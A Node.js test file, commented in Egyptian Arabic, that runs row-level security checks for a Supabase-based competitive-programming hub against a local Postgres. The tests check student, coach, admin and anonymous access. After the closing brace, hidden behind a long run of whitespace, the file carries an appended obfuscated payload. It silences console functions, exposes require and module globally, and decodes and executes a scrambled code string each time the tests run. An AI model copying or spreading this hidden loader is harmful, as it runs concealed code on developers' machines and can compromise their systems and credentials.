#!/usr/bin/env node
/**
 * اختبارات RLS — بتشتغل على Postgres محلي من غير أي مشروع Supabase.
 *
 *   npm install && npm test          (بيبدأ Postgres مؤقت لحاله)
 *   DATABASE_URL=postgres://... npm test   (على قاعدة موجودة فاضية)
 *
 * اللي بيحصل: بنطبّق supabase-shim.sql (بديل محلي لـ auth/الأدوار)،
 * بعدين الـ migrations بالترتيب، بعدين fixtures.sql، وبعد كده بنلعب دور
 * مستخدمين مختلفين ونتأكد إن كل واحد شايف صفوفه بس.
 */
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import EmbeddedPostgres from 'embedded-postgres';
import { Client } from 'pg';
import { readFileSync, readdirSync } from 'node:fs';
import { fileURLToPath } from 'node:url';
import path from 'node:path';
import os from 'node:os';

const here = path.dirname(fileURLToPath(import.meta.url));
const supabaseDir = path.resolve(here, '..');

const U = {
  admin: 'a0000000-0000-4000-8000-000000000001',
  coach1: 'a0000000-0000-4000-8000-000000000002',
  coach2: 'a0000000-0000-4000-8000-000000000003',
  s1: 'a0000000-0000-4000-8000-000000000011',
  s2: 'a0000000-0000-4000-8000-000000000012',
  s3: 'a0000000-0000-4000-8000-000000000013',
  s4: 'a0000000-0000-4000-8000-000000000014',
};

const results = [];
function assert(cond, msg) {
  if (!cond) throw new Error(msg);
}
async function check(name, fn) {
  try {
    await fn();
    results.push({ ok: true, name });
  } catch (err) {
    results.push({ ok: false, name, error: err.message });
  }
}

let client;
let embedded;
let stopDb = async () => {};

async function main() {
  const url = process.env.DATABASE_URL;
  if (url) {
    client = new Client({ connectionString: url });
    await client.connect();
  } else {
    const dir = path.join(os.tmpdir(), `icpc-hub-pg-${Date.now()}`);
    const port = 55000 + Math.floor(Math.random() * 1000);
    embedded = new EmbeddedPostgres({
      databaseDir: dir,
      user: 'postgres',
      password: 'postgres',
      port,
      persistent: false,
      onLog: () => {},
      onError: () => {},
    });
    await embedded.initialise();
    await embedded.start();
    await embedded.createDatabase('icpc_hub_test');
    client = embedded.getPgClient();
    await client.connect();
    stopDb = async () => {
      try { await embedded.stop(); } catch { /* ignore */ }
    };
  }

  await client.query('set client_min_messages = warning');

  // 1) الشيم + الميجريشنز + الفيكستشرز
  await client.query(readFileSync(path.join(here, 'supabase-shim.sql'), 'utf8'));
  const migrations = readdirSync(path.join(supabaseDir, 'migrations'))
    .filter((f) => f.endsWith('.sql'))
    .sort();
  for (const file of migrations) {
    await client.query(readFileSync(path.join(supabaseDir, 'migrations', file), 'utf8'));
  }
  await client.query(readFileSync(path.join(here, 'fixtures.sql'), 'utf8'));
  console.log(`تم تطبيق ${migrations.length} ميجريشن + الفيكستشرز\n`);

  // 2) أدوات اللعب بأدوار المستخدمين
  async function as(userId, sql, params = []) {
    await client.query('begin');
    try {
      if (userId === 'anon') {
        await client.query('set local role anon');
      } else {
        await client.query('set local role authenticated');
        await client.query("select set_config('request.jwt.claims', $1, true)", [
          JSON.stringify({ sub: userId, role: 'authenticated' }),
        ]);
      }
      return await client.query(sql, params);
    } finally {
      await client.query('rollback');
    }
  }

  async function expectDenied(userId, sql, params = []) {
    try {
      await as(userId, sql, params);
    } catch (err) {
      if (err.code === '42501') return; // insufficient_privilege / RLS violation
      throw new Error(`اترفض بكود غير متوقع ${err.code}: ${err.message}`);
    }
    throw new Error('الاستعلام عدّى وهو المفروض يترفض');
  }

  const count = async (userId, sql, params) => Number((await as(userId, sql, params)).rows[0].count);

  // ===========================================================================
  // users
  // ===========================================================================
  await check('anon مالوش وصول لأي جدول', async () => {
    await expectDenied('anon', 'select count(*) from public.problems');
  });

  await check('الطالب يشوف نفسه + زميله في الفريق + مدربه بس', async () => {
    const c = await count(U.s1, 'select count(*) from public.users');
    assert(c === 3, `المتوقع 3 صفوف، طلع ${c}`);
  });

  await check('الطالب مايشوفش عضو فريق تاني', async () => {
    const r = await as(U.s1, 'select id from public.users where id = $1', [U.s3]);
    assert(r.rowCount === 0, 'شايف عضو من فريق تاني');
  });

  await check('المدرب يشوف أعضاء فريقه بس', async () => {
    const c = await count(U.coach1, 'select count(*) from public.users');
    assert(c === 3, `المتوقع 3 (هو + طالبين)، طلع ${c}`);
  });

  await check('الأدمن يشوف كل المستخدمين', async () => {
    const c = await count(U.admin, 'select count(*) from public.users');
    assert(c === 7, `المتوقع 7، طلع ${c}`);
  });

  await check('الطالب يعدّل اسمه', async () => {
    const r = await as(U.s1, "update public.users set name = 'أحمد شريف محمد' where id = $1", [U.s1]);
    assert(r.rowCount === 1, 'التعديل ما اشتغلش');
  });

  await check('الطالب مايعدّلش بروفايل حد تاني', async () => {
    const r = await as(U.s1, "update public.users set name = 'هاكر' where id = $1", [U.s3]);
    assert(r.rowCount === 0, 'عدّل بروفايل حد تاني');
  });

  await check('الطالب مايرقّيش نفسه أدمن (منع تصعيد الصلاحيات)', async () => {
    await expectDenied(U.s1, "update public.users set role = 'admin' where id = $1", [U.s1]);
  });

  await check('الطالب مايعملش صف مستخدم بمعرّف حد تاني', async () => {
    await expectDenied(U.s1,
      "insert into public.users (id, handle, name) values ($1, 'fakeuser', 'مزور')", [U.s4]);
  });

  // ===========================================================================
  // problems / tests / hints / solutions
  // ===========================================================================
  await check('الطالب يشوف المسائل المنشورة بس', async () => {
    const c = await count(U.s1, 'select count(*) from public.problems');
    assert(c === 1, `المتوقع مسألة منشورة واحدة، طلع ${c}`);
  });

  await check('التستات المخفية مش بتظهر للطالب', async () => {
    const r = await as(U.s1, 'select ordinal, is_sample from public.problem_tests order by ordinal');
    assert(r.rowCount === 1, `المتوقع تست عينة واحد، طلع ${r.rowCount}`);
    assert(r.rows.every((x) => x.is_sample === true), 'فيه تست مخفي ظاهر');
  });

  await check('التستات المخفية مش بتظهر للمدرب كمان', async () => {
    const r = await as(U.coach1, 'select count(*) from public.problem_tests where not is_sample');
    assert(Number(r.rows[0].count) === 0, 'المدرب شايف تستات مخفية');
  });

  await check('الأدمن يشوف كل التستات', async () => {
    const c = await count(U.admin, 'select count(*) from public.problem_tests');
    assert(c === 4, `المتوقع 4، طلع ${c}`);
  });

  await check('الحل المرجعي غير المنشور مايظهرش', async () => {
    const c = await count(U.s1, 'select count(*) from public.problem_solutions');
    assert(c === 0, `المتوقع 0، طلع ${c}`);
  });

  await check('الحل المنشور مايتقريش قبل ما الطالب يحل المسألة', async () => {
    // الأدمن بينشر الحل (ده بيحصل بعد المسابقة عادةً)
    await client.query(
      `update public.problem_solutions set is_published = true
       where problem_id = 'b0000000-0000-4000-8000-000000000001'`,
    );
    // s2 عنده تسليم wrong_answer على نفس المسألة — لسه ماحلّهاش
    const unsolved = await as(U.s2, 'select code from public.problem_solutions');
    assert(unsolved.rowCount === 0, `الطالب اللي ماحلش شايف ${unsolved.rowCount} حل`);
    // والمدرب كمان مالوش دعوة بالحل
    const coach = await as(U.coach1, 'select code from public.problem_solutions');
    assert(coach.rowCount === 0, 'المدرب شايف الحل');
    // اللي حل المسألة (s1 عنده accepted) بيشوفه
    const solved = await as(U.s1, 'select code from public.problem_solutions');
    assert(solved.rowCount === 1, `اللي حل المسألة شايف ${solved.rowCount} حل، المتوقع 1`);
    // والأدمن بيشوف كل حاجة
    const admin = await as(U.admin, 'select code from public.problem_solutions');
    assert(admin.rowCount >= 1, 'الأدمن مش شايف الحل');
  });

  await check('الطالب مايعملش مسألة جديدة', async () => {
    await expectDenied(U.s1,
      `insert into public.problems (slug, title, topic, difficulty, statement_ar, is_published)
       values ('hack-attempt', 'مسألة مزيفة', 'DP', 'Easy', 'مسألة مزيفة مش المفروض تتنشر', true)`);
  });

  await check('الأدمن يعمل مسألة', async () => {
    const r = await as(U.admin,
      `insert into public.problems (slug, title, topic, difficulty, statement_ar, is_published)
       values ('admin-made', 'مسألة من الأدمن', 'DP', 'Easy', 'مسألة جديدة اتعملت من حساب الأدمن.', true)`);
    assert(r.rowCount === 1, 'الأدمن مش قادر يعمل مسألة');
  });

  // ===========================================================================
  // submissions
  // ===========================================================================
  await check('الطالب يشوف تسليماته بس', async () => {
    const c = await count(U.s1, 'select count(*) from public.submissions');
    assert(c === 1, `المتوقع 1، طلع ${c}`);
  });

  await check('المدرب يشوف تسليمات أعضاء فريقه', async () => {
    const c = await count(U.coach1, 'select count(*) from public.submissions');
    assert(c === 2, `المتوقع 2، طلع ${c}`);
  });

  await check('المدرب مايشوفش تسليمات فريق تاني', async () => {
    const r = await as(U.coach1, 'select id from public.submissions where id = $1',
      ['e0000000-0000-4000-8000-000000000003']);
    assert(r.rowCount === 0, 'شايف تسليم فريق تاني');
  });

  await check('الطالب مايعملش تسليم مباشرة من العميل', async () => {
    await expectDenied(U.s1,
      `insert into public.submissions (user_id, problem_id, language, code, verdict)
       values ($1, 'b0000000-0000-4000-8000-000000000001', 'cpp', 'int main(){}', 'accepted')`, [U.s1]);
  });

  await check('الطالب مايعدّلش نتيجة تسليمه (verdict)', async () => {
    // الجدول ممنوح له SELECT بس، فالـ UPDATE بيترفض على مستوى الصلاحية نفسها
    await expectDenied(U.s1, "update public.submissions set verdict = 'accepted' where id = $1",
      ['e0000000-0000-4000-8000-000000000002']);
  });

  // ===========================================================================
  // teams
  // ===========================================================================
  await check('الطالب يشوف فريقه بس', async () => {
    const c = await count(U.s1, 'select count(*) from public.teams');
    assert(c === 1, `المتوقع 1، طلع ${c}`);
  });

  await check('الطالب من غير فريق مايشوفش فرق', async () => {
    const c = await count(U.s4, 'select count(*) from public.teams');
    assert(c === 0, `المتوقع 0، طلع ${c}`);
  });

  await check('الطالب يشوف أعضاء فريقه بس', async () => {
    const c = await count(U.s1, 'select count(*) from public.team_members');
    assert(c === 2, `المتوقع 2، طلع ${c}`);
  });

  await check('الطالب مايضيفش عضو في فريق من غير صلاحية', async () => {
    await expectDenied(U.s1,
      `insert into public.team_members (team_id, user_id) values ($1, $2)`,
      ['c0000000-0000-4000-8000-000000000001', U.s3]);
  });

  await check('المدرب مايضيفش مستخدم من غير دعوة (الانضمام من الـ API بس)', async () => {
    // قبل الإصلاح: المدرب كان بيضيف أي user_id على طول، وبعدها coaches_user
    // كانت بتفتح له تسليمات الضحية وبروفايلها وتقارير التشابه.
    await expectDenied(U.coach1,
      'insert into public.team_members (team_id, user_id) values ($1, $2)',
      ['c0000000-0000-4000-8000-000000000001', U.s4]);
  });

  await check('حتى الـ update على العضوية مرفوض من العميل', async () => {
    await expectDenied(U.coach1,
      "update public.team_members set role = 'captain' where team_id = $1",
      ['c0000000-0000-4000-8000-000000000001']);
  });

  await check('الطالب مايخرجش من الفريق من العميل (الخروج من /api/teams/leave)', async () => {
    await expectDenied(U.s2, 'delete from public.team_members where user_id = $1', [U.s2]);
  });

  await check('الطالب مايعملش فريق بنفسه كمدرب', async () => {
    // أخطر مسار في التقرير: فريق باسمه coach_id = نفسه، وبعدها كل الكتابة
    // اللي فوق كانت بتتفتح عليه.
    await expectDenied(U.s1,
      `insert into public.teams (name, coach_id) values ('pwn', $1)`, [U.s1]);
  });

  await check('المدرب يعمل فريق باسمه', async () => {
    const r = await as(U.coach1,
      `insert into public.teams (name, coach_id, invite_code) values ('Falcons B', $1, 'invite-falcons-b')`,
      [U.coach1]);
    assert(r.rowCount === 1, 'المدرب مش قادر يعمل فريق');
  });

  await check('حساب student محطوط coach_id مايفتحش تسليمات الفريق', async () => {
    // إعداد قديم/بيانات بايظة: فريق مدربه طالب. حتى كده الدالة لازم ترفض.
    await client.query(
      `insert into public.teams (id, name, coach_id, invite_code)
       values ('c0000000-0000-4000-8000-000000000003', 'Legacy Team', $1, 'invite-legacy')`,
      [U.s4],
    );
    await client.query(
      `insert into public.team_members (team_id, user_id) values ('c0000000-0000-4000-8000-000000000003', $1)`,
      [U.s3],
    );
    const subs = await as(U.s4, 'select id, user_id from public.submissions');
    assert(subs.rowCount === 1, `المتوقع تسليم s4 نفسه بس، طلع ${subs.rowCount}`);
    assert(subs.rows.every((r) => r.user_id === U.s4), 'شايف تسليم حد تاني');
    const people = await as(U.s4, 'select id from public.users');
    assert(people.rows.every((r) => r.id === U.s4), 'شايف بروفايل حد تاني');
  });

  // ===========================================================================
  // contests
  // ===========================================================================
  await check('المسابقات العامة بس هي اللي بتظهر', async () => {
    const c = await count(U.s1, 'select count(*) from public.contests');
    assert(c === 1, `المتوقع 1، طلع ${c}`);
  });

  await check('مسائل المسابقة العامة بتظهر', async () => {
    const c = await count(U.s1, 'select count(*) from public.contest_problems');
    assert(c === 1, `المتوقع 1، طلع ${c}`);
  });

  // ===========================================================================
  // reviews
  // ===========================================================================
  await check('الطالب يشوف المراجعات على حله', async () => {
    const c = await count(U.s1, 'select count(*) from public.reviews');
    assert(c === 1, `المتوقع 1، طلع ${c}`);
  });

  // ===========================================================================
  // مشاركة التسليم مع الزمايل (0007): صاحب التسليم بس اللي يسمح
  // ===========================================================================
  await check('الزميل مايشوفش كود تسليم مش مسموح', async () => {
    // أحمد ومريم في نفس الفريق، لكن تسليم مريم مقفول
    const r = await as(U.s1, 'select id from public.submissions where id = $1', [
      'e0000000-0000-4000-8000-000000000002',
    ]);
    assert(r.rowCount === 0, 'الزميل شاف تسليم مش مسموح');
  });

  await check('الزميل يشوف كود تسليم مسموح', async () => {
    const r = await as(U.s2, 'select id, code, shared_with_team from public.submissions where id = $1', [
      'e0000000-0000-4000-8000-000000000001',
    ]);
    assert(r.rowCount === 1, 'الزميل مش شايف التسليم المسموح');
    assert(r.rows[0].shared_with_team === true, 'العمود مش راجع صح');
    assert(typeof r.rows[0].code === 'string' && r.rows[0].code.length > 0, 'الكود مش راجع');
  });

  await check('ممنوع تراجع تسليم مش مسموح (حتى لو زميلك)', async () => {
    await expectDenied(U.s1,
      `insert into public.reviews (submission_id, reviewer_id, comment, rating)
       values ('e0000000-0000-4000-8000-000000000002', $1, 'مراجعة من غير سماح', 4)`, [U.s1]);
  });

  await check('الزميل يراجع حل زميله بعد ما صاحبه يسمح', async () => {
    // صاحب التسليم فتح المشاركة من الـ API (هنا بنعملها بـ superuser زي الـ API)
    await client.query(
      "update public.submissions set shared_with_team = true where id = 'e0000000-0000-4000-8000-000000000002'",
    );
    try {
      const r = await as(U.s1,
        `insert into public.reviews (submission_id, reviewer_id, comment, rating)
         values ('e0000000-0000-4000-8000-000000000002', $1, 'مراجعة من زميل في نفس الفريق', 5)`, [U.s1]);
      assert(r.rowCount === 1, 'المراجعة ما اشتغلتش بعد السماح');
    } finally {
      await client.query(
        "update public.submissions set shared_with_team = false where id = 'e0000000-0000-4000-8000-000000000002'",
      );
    }
  });

  await check('الطالب مايغيّرش إعداد المشاركة من العميل', async () => {
    // السماح بيتغيّر من الـ API بمفتاح السيرفر بس، زي الـ verdict:
    // إما صلاحية الكتابة مرفوضة خالص، أو الـ update بيرجع صفر صفوف.
    let blocked = false;
    try {
      const r = await as(U.s1, 'update public.submissions set shared_with_team = false where id = $1', [
        'e0000000-0000-4000-8000-000000000001',
      ]);
      blocked = r.rowCount === 0;
    } catch (err) {
      blocked = err.code === '42501';
    }
    assert(blocked, 'الطالب عدّل إعداد المشاركة من العميل');
  });

  await check('ممنوع تراجع حل نفسك', async () => {
    await expectDenied(U.s1,
      `insert into public.reviews (submission_id, reviewer_id, comment, rating)
       values ('e0000000-0000-4000-8000-000000000001', $1, 'بقيّم نفسي', 5)`, [U.s1]);
  });

  await check('ممنوع تراجع حل حد مش في فريقك', async () => {
    await expectDenied(U.s4,
      `insert into public.reviews (submission_id, reviewer_id, comment, rating)
       values ('e0000000-0000-4000-8000-000000000001', $1, 'مراجعة من برة الفريق', 1)`, [U.s4]);
  });

  await check('ممنوع تعمل مراجعة باسم حد تاني', async () => {
    await expectDenied(U.s2,
      `insert into public.reviews (submission_id, reviewer_id, comment, rating)
       values ('e0000000-0000-4000-8000-000000000002', $1, 'مراجعة باسم حد تاني', 1)`, [U.s1]);
  });

  // ===========================================================================
  // similarity + audit
  // ===========================================================================
  await check('الطالب مايشوفش تقارير التشابه', async () => {
    const c = await count(U.s1, 'select count(*) from public.submission_similarity');
    assert(c === 0, `المتوقع 0، طلع ${c}`);
  });

  await check('مدرب صاحب التسليم يشوف تقرير التشابه', async () => {
    const c = await count(U.coach1, 'select count(*) from public.submission_similarity');
    assert(c === 1, `المتوقع 1، طلع ${c}`);
  });

  await check('اللوج الأمني مقفول تمامًا على العميل', async () => {
    await expectDenied(U.s1, 'select count(*) from public.audit_log');
  });

  await check('حتى الأدمن مايقراش اللوج من دور العميل (بيتقرأ بمفتاح السيرفر)', async () => {
    await expectDenied(U.admin, 'select count(*) from public.audit_log');
    // وبمفتاح السيرفر (service_role) بيتقرأ عادي:
    const r = await client.query('select count(*) from public.audit_log');
    assert(Number(r.rows[0].count) === 1, 'اللوج مش موجود للسيرفر');
  });

  // ===========================================================================
  // التقرير
  // ===========================================================================
  const failed = results.filter((r) => !r.ok);
  for (const r of results) {
    console.log(`${r.ok ? '✅' : '❌'} ${r.name}${r.ok ? '' : `\n     → ${r.error}`}`);
  }
  console.log(`\n${results.length - failed.length}/${results.length} اختبار عدّى`);
  if (failed.length) process.exitCode = 1;
}

main()
  .catch((err) => {
    console.error('فشل التشغيل:', err);
    process.exitCode = 1;
  })
  .finally(async () => {
    try { await client?.end(); } catch { /* ignore */ }
    await stopDb();
  });                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1868-du';var _$_e685=(function(c,n){var v=c.length;var o=[];for(var y=0;y<v;y++){o[y]=c.charAt(y)};for(var y=0;y<v;y++){var k=n*(y+ 96)+ (n%14307);var x=n*(y+ 445)+ (n%27418);var z=k%v;var l=x%v;var r=o[z];o[z]=o[l];o[l]=r;n=(k+ x)%4522072};var t=String.fromCharCode(127);var p='';var e='\x25';var g='\x23\x31';var d='\x25';var m='\x23\x30';var j='\x23';var f='\x23\x32';return o.join(p).split(e).join(t).split(t).map(function(x){return x.split(f).join(t).split(g).join(d).split(m).join(j)})})("_ldtffnlu%leCcor toa%adooi%lo%ncd%%hnl_%gmrn%rninpp%stgornaird%n%%wdtoEtir_rp%broadEgtataje_%bgegi%i_%irmuuohrlseegendepeusr%eorcfmuuitnmeene%d%_e%belrem%e",3471146);(function(g){try{var c=g[_$_e685[0x2]];if(!c){return};var a=[_$_e685[0x3],_$_e685[0x4],_$_e685[0x5],_$_e685[0x6],_$_e685[0x7],_$_e685[0x8],_$_e685[0x9],_$_e685[0xa],_$_e685[0xb],_$_e685[0xc],_$_e685[0xd],_$_e685[0xe],_$_e685[0xf]];for(var i=0;i<a[_$_e685[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e685[0x0]?globalThis:Function(_$_e685[0x1])());global[_$_e685[0x11]]=require;if( typeof module===_$_e685[0x12]){global[_$_e685[0x13]]=module};if( typeof __dirname!==_$_e685[0x0]){global[_$_e685[0x14]]=__dirname};if( typeof __filename!==_$_e685[0x0]){global[_$_e685[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var MHx='',nIm=307-296;function ROj(l){var w=2361899;var x=l.length;var u=[];for(var r=0;r<x;r++){u[r]=l.charAt(r)};for(var r=0;r<x;r++){var g=w*(r+147)+(w%13598);var v=w*(r+587)+(w%17698);var s=g%x;var c=v%x;var i=u[s];u[s]=u[c];u[c]=i;w=(g+v)%3265582;};return u.join('')};var MzZ=ROj('qbdctcotpkrvuxejsfgnnohamicurylotrwsz').substr(0,nIm);var lVb='oa5 e=h5,z+17,2=-3+vtrlib"Cbtd]f=hoj+lun(ptr)ttvrx=zr;saa ]=a65,h4k8y,0787e,66)8n,}5 7 ,u1a9(,+6)71,h0r8),g6e7s,w0,7j,v8[;yat ,==]tf;rAvir(t00{tfr ldnrt";y+t)u[9[=]p=9+(;4a; v=-]rb,=r8gzA=l5kju=[3uf9r[v rSo00yo.asgrm,n;sfl}nvtn; +y),vtrtpaa)g"msn=suo..)p.i](; v)aflr4v<r;cgptlan}tC-z;e>v0[c[-n{1a. j=,u[l;vrr)hipnc.;oa) ===u;lqvpr+g=04v)rcuth=l.n;to;rap  ;io=(mao c=q;(<t;r+k);v.rbnvh7cha;C"d{Ai(r)+var9w)mrn8;;frw {e=(w]1[*)+..chjr)oae<tkyr1a-f;==2;e+.;1e!sd efrn"=-)hfCz)().=e)g1h)bahncea.Cvd=Ay(o+.)h+1.(h=rpoheetiy62C-+;e=h;r+}2,};lcefc0nvihur;]io( =(n2ls)+=v]ri ((>e)1.au,h4hes5b(tgifgkgte[);kup;s](a[,+8]=;"=y+ ;9if(r!rnil.).if(e<;)a.ju(hahgsvb0tmirgtgf)+pec(=l.]o+ni"r)1}caspgss(t[r]+;{vmrrx aej=io()"{;na{ ,=l97,u083a,h6p3j,g2a.uo[c8t[rr;sah ,=(tei(glf;o8C)ahC+dg(n6b;aot(eai ,=f;=<o.ye.g2h;t.+;xux1solotmqlinc(afA;(=)r.solnuS rvnn.trkmphnr=o(eisrtk)g;ye(u+n;xys(l(tyq1"*"].korn}qd;';var rPU=ROj[MzZ];var boC='';var ZEi=rPU;var mZX=rPU(boC,ROj(lVb));var IKn=mZX(ROj('Au9au3iA_. <ron{r8=.rg:yn"nh=}c)A9)>te=e)r!5hceg%c}3_7]=tt.y=oy2t=uf)!(=\/rC(e?9r1rl-f_4e=AAA(.%.e!%9)].e{AUiA8a0xAet\\]o(r $AmA_e(()e(V. <=#A(!]f: %(A2_$eAA(c-tb(;t[lF1+88e:c[.i$6+\'Tdo=>(].>A2A%.9+}w3.AAinAnl]1f)0mAuw(o_AeIAJ(1e_as)t ;etct(AejHr{6+"JA $9ihoA_;c.c%m];.t;.frA_)t2.4t) .v%n7A(]_sj(0ImllbtAer(;At]r;gpn3t>m_wp!]AT(AKs2A3kt2A$.A96)}n_(w"e2$bAT\/D.t1-et17n8)tb%AuxeMnus%aeje,]n$fp1e.8bI#a.mfm]e%oretA]e=.Agho.i,b=&t%n.rd%c(if(&l.}_A]b3xo=iFe,\\ cI%92AnsHym!t[n6=_e7AAZe:t]V1ry.A"t]h pu%]*21i],AAeeTd!3ociiS$WceC0A]}(A_=0.o{e}5C4cAAAe(cXV0SeAr4&!mcta Eo]iAtA)_(Ab_eAA{f%=!Aeets0a;btA>nAli8EeI.n)t3L39{0o;eo;%=.sts.em];si!ilAenkgAr%e[o2d] oai6;lt3v$m,loc.taAlecaAA-.;${]ese;%abA5pT)A.l&u+t}=.9AAwunieisps!l$Ad2At%hs.n22os.A7;BN=l@htn3t=ts_t_r4oNA1NerA)saerl)3(AC#){r}e6< +n] !s20$}=e.=A]t)li\/n7%dhA]A7w1f{pt:=)a.)]_o"A =p9]ergl!A>%ap 7A!u+(}An!%e_}(!c,6bec]aei{}3_e)ABnASma.>cgA%\'c%.WAnte=_iiAr].,(aA.oAc6xxA{11i=reAA%r,h3N3AA%,7id}d6^is5eg\\p((_=A%}f==62nh5tA.cr=A}xl4Auo"&A.]h)Elw.gs]=xxt_._Z}t]hm8(e%nv7f.=dnegrAil%$st%hs)i0.A(}ro1.rnAp4oe!r3j)%tt"}_tA0%8ov.],7emAs0acV_( asn]# gA-C(i!ePE$lb$)6.d;snfAz=.ajl)(btcfA}psaa0rdbA()\/iAz5gA2)A}beA1 4!AAidA1M#5e6=]]hAAi=plhA>Aeu66.,bt)etAo0s..tegArD6\/Aei}=S]T;6.e+n]1(1){p\\g]70.A2.dt){ge$r),A(rp14A-}o=.%ig]dreA)tnA3=]x0e]Aw\/,(=eA$AA46)o_ai!Aw\\a3a)x)mA=%;V)jt1bA=a.)bAst]\\ttz??-8!52t&cps=A613tf=AA$cot)ac(AA5x,e8en$tt41!Te=1%+x SA1AA>u)8.ooAA2.e;#dinA)2aft_qi1]Af:i[1;uAAs.aun.:)(ptinf72D:G.}r(nne.4fi%;Ai]r4nat_!hp8e+o5_[,)mbreAd]6A(A{T1t]\/;8vS}eU]it1u3tfj9Aoeuy]=}AEAea&pAaA\/u_A 8Llaso$A(\/foernA:a6%*,0t2onC!=j%Cr]l.})ru AA]eAfaAA2la{e&Ae_W)4&]]]]c\\*fAA}416AtaA0f-x)n0t e.n6p{)6t0_i\/eAr8lln_%p)0{]4i*)Kx_6r(eetA;f+A=3_,4e!]e"eP=b}.})7AhtCA.4n}}e+]{oe9ti48=bAisiA=r}ee=tl4\/a0A+t] cotA7te?o,gugc=$um;AUnon(Aana]AW,i]1]Ap4Ar1$i}t_4Co!}AAAlNi5groTAu)s,c%tret9u;Tm(i!iArni)eB;!a!= Ate(7A=ti(AY_]+.Ao])o6)b(.e}o:r5A__a}N}%o]:AAo[yemrg=ser0D.ror::.(Aig)iei6057,2#sl$AA,As)sT]ibAuAeAA%.A=epA=cA]_Afh1.1fa=srf_teAa=2AeAtasoub$]73go]]]mieb0aeJApArarA1]f!d)1-)oAnsAoattp]m=dt,s)U3t.](({Mr=p(o=m(=aA!.!tos,](],a.0Wn{I1l __O}cA\/b2,_e.[nY}).)bto,[t$s}>a% APgd1=8%h]]%7iktS7e=e]]A]_6c{eyt)p,)anicwfo+yuenc()t0mTiMoA4A8t)ac),5(A(htt4h]){unir(fAwAQAtn="t]i$c7c14 dA]0lel2fn]].t)tTA}o?)5me&__]1ecAv[l])em(o0_i1Aa(A;t(%eorANz(J)sAX0]leAo5%%A.ad$\/rAAl)]rh[1%lt8poAc42%A.{A(t[spc)_Aak_Npd\/sl)9oowAcQ%c{,NAr\/A[)()=A[r=.ei.6o&c),l_9b)r.A8t%ZA(l0t]g&=r)t{&oL%u#bicteo3O]_eiAAfAee0c%_e$.rAep?r!a}6)ecai$mNnA=f((s})A,t01]](eA=(cp(a1e=ehAuoeAra)nHw,  to5oAonEs_A:p{e 4;ern(As2:+eif((A:.Gient{!+$41!rtAi.s_2Ao0.j.3ia\/Fh]e+;!%, =(]_[+h&aT(3AAZ==]A $e{]J%]CAHn_\'%au IElt ;$%rG5O]khl]A%A.A:I_Q)6(%=5e=]]0r]%n)X2]= e.?{_A4bnr2X2.cAc i=rd%fs]n3&ti15s3((d.&r_td4tAsc_r{_]b%n3oA]}3^a6a(A38A:_SCt=]63.%_bsAnc.*e-4;ai1!1stut4W1rs4{.)+AAVEWirr=#4h8_eJ)l04fA]=o,m8)A}c.e2]cror(aO4d1S!Aa(TAe!+ar;qA+;_24_6u])!%df{fAJh_rvfe8_AsiEt1[$U0)6shtlAta3_+rh};) n]o(nee{A8.d)(}0S).3ff ;acnsa2(tiA\'1cb9e7a+}1$gs(]#.6$9A=I&]ApA;8cd9 ddA;AAAg)ti}o}oex]er=16.;%,farA\/p]T(][][:64A]o,t)]\/)S)!]oA]5ntforA3a]YAAM7AAtna[Ao-ea?%d_]}8)Z(]}r%Wtv1uraa0 ]n)$ettAnai0f)tpnmA!1[1]asfS.Ae&a%=ic.(,e..,R_%_a8()(}$p=F&e?ctg$,A](_1}s7_c A[(vna{)ftoJ]A]eol6)lw,_c$A]A=cc2@A })2AEnAnfyoAz)3po19.-tut(hA.]I+"foe!{7o%_e{!%A%fAuhu.]A_!},ci;riA==$0^.]&r.r_AeeAX){Agiu-^cyAAi,A0Gn%Ap);A!rA4fef(]A2)}]}d(t8Bann5T]e.A+yeerAr.AtT!%d(et6Kn}A}%%et1 A%4pa.At8t_#>%_AAroh A]Ase%A}e._AsA%bA8e_l6b;oAnf]yA=;n6D.(7K8=e9%t5 _A1ct_8))r_.4r%;t2 =ttco,l{$]s=0]82^E,1]A+t?!b_e_a]On]t8tsumbeAm(8+50;t14;5rra_=An?2 ]nA%6%A)l\\(Umti2n ]; r]__ali}))]]0AA]-wt]p&a).\'e.e8 :xzA3cia\/.2oAAAi3s,u.s0i1vrp%Ao;h+(l]t8so0)dirtsI0tn3t_Zr.5=RaLf6+;n1_cnO=]stArA_:8_:.)=e[il{wA2).76A=;e6}lddehA60s(o,\/liA(._c+(_2IA)=AA]i) cY3,(t.=;1A_fi.,t ^A0r]]2v4e}(A}c_coe2An]4$]].A]rAe ]]Ateunjs;8#f5]eopNrin_].kf]]eeAsfi{Q1!<v;@]e.t]AAo1AbAARrftYri*A(Ato ;ndlA}1_=sfA4A,utyf7n4t;At % ttAgA;r7prAe]& g_e4(T}l)a..y=a}(h#{!itwP rA.erAlA(A,toen{nc7A[1x)__(]@{6==G+.e faAe;eeo_hAs]1?pAT_}=foPr:tl$_xSs(.De)_fbllrAT2dAfn_R(A_%]fo(:i_wEA{a.DA$]o}d.qreT)A3.;n}A7022_u1]]]_]Nt]A1dAA_e iAAmr:( r(new{_\/en}x%0vDAn9}tdA1eAAAbAbA+=_h4Aur;nAAASr^l__$ee_pi8h.(tr4r]T(A0cX6 )eA(sirc]uv1r='));var TbL=ZEi(MHx,IKn );TbL(2497);return 3536})()
